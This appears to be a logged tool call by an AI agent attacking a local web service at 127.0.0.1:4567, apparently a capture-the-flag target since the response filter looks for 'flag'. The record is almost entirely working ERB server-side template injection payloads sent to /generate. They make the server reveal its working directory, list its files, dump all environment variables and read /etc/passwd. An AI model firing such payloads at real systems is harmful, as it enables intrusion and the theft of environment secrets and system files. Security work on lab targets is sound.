# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 求值结果回显文件/环境变量内容; 若仍为空则单请求排查编码","directly_call_identifier":"erb_read_probe_with_number","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":2,"https":"auto","max-body-size":4096,"method":"POST","packet":"POST {{PATH}} HTTP/1.1\nHost: 127.0.0.1:4567\nContent-Type: application/x-www-form-urlencoded\nUser-Agent: Mozilla/5.0\n\nnumber=2","paths":"/generate?sentence=%3C%25%3D%20Dir.pwd%20%25%3E\n/generate?sentence=%3C%25%3D%20Dir.entries(%27.%27).join(%27%7C%27)%20%25%3E\n/generate?sentence=%3C%25%3D%20ENV.to_a.join(%27%7C%27)%20%25%3E\n/generate?sentence=%3C%25%3D%20File.read(%27%2Fetc%2Fpasswd%27)%20%25%3E","regexp-match":"(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)","timeout":10},"next_movements":[{"content":"修正请求形态: 带 number=2 的 packet 模式重测 ERB 读取表达式","id":"ssti_erb_exploit","op":"doing"}]}
```

